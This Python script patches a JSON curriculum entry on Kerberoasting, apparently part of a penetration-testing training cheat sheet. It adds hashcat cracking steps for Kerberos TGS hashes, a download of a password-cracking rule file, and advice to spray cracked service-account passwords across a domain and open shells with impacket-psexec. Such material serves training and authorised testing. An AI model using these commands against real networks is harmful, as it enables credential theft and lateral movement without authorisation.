"""v3-ad-3 Kerberoasting: grep the account names, OneRule fallback download,
HTTP/web* service row rewritten with link buttons."""
import json
p = 'curriculum.json'; c = json.load(open(p)); x = {i['id']: i for i in c}['v3-ad-3']
A = x['alternatives']

# 1. after the first rockyou line: list the accounts the file holds a hash for
i = next(n for n, m in enumerate(A) if m.get('cmd') == 'hashcat -m 13100 kerberoast.txt /usr/share/wordlists/rockyou.txt')
assert not any('\\K[^' in (m.get('cmd') or '') for m in A)
A.insert(i + 1, {
    "cmd": "grep -oP '^\\$krb5tgs\\$23\\$\\*\\K[^\\$]+' kerberoast.txt",
    "explanation": "See what's in the file first: lists every account the file has a hash for. Run it against --show after each rule pass to see which accounts are still left",
    "section": "CRACK", "env": "kali"})

# 2. OneRuleToRuleThemAll: Kali's john package ships it; download if this Kali lacks it
j = next(n for n, m in enumerate(A) if 'OneRuleToRuleThemAll' in (m.get('cmd') or ''))
A[j]['explanation'] = ("Heaviest: OneRuleToRuleThemAll (52k rules) - slow but broad. Kali's john package ships it "
                       "in /usr/share/john/rules. Background it and work another path")
A[j + 1:j + 1] = [
    {"cmd": "mkdir -p ~/rules && wget -qO ~/rules/OneRuleToRuleThemAll.rule https://raw.githubusercontent.com/NotSoSecure/password_cracking_rules/master/OneRuleToRuleThemAll.rule",
     "explanation": "Download once, from the NotSoSecure repo",
     "section": "CRACK", "env": "kali", "fallback": True,
     "useWhen": "hashcat says the rule file does not exist (a Kali without it in /usr/share/john/rules)"},
    {"cmd": "hashcat -m 13100 kerberoast.txt /usr/share/wordlists/rockyou.txt -r ~/rules/OneRuleToRuleThemAll.rule",
     "explanation": "The same OneRule run from the downloaded copy - slow but broad",
     "section": "CRACK", "env": "kali", "fallback": True,
     "useWhen": "you downloaded it to ~/rules"},
]

# 3. HTTP / web* row, same shape as the MSSQLSvc row, with link buttons
h = next(m for m in A if m.get('section') == 'SERVICE ACCOUNT TYPES' and m['explanation'].startswith('HTTP / web*'))
h['explanation'] = ("HTTP / web* → IIS app-pool account, usually local admin on the web server. Spray it across the AD set "
                    "(nxc smb -u <acc> -p <crack>); (Pwn3d!) means local admin → impacket-psexec <DOMAIN>/<acc>:'<crack>'@<ip> for a shell")
h['links'] = [["v3-ad-7", "PsExec / WMI / WinRM"], ["v3-shell-3", "Shells & Payloads"]]

json.dump(c, open(p, 'w'), indent=1, ensure_ascii=False); open(p, 'a').write('\n')
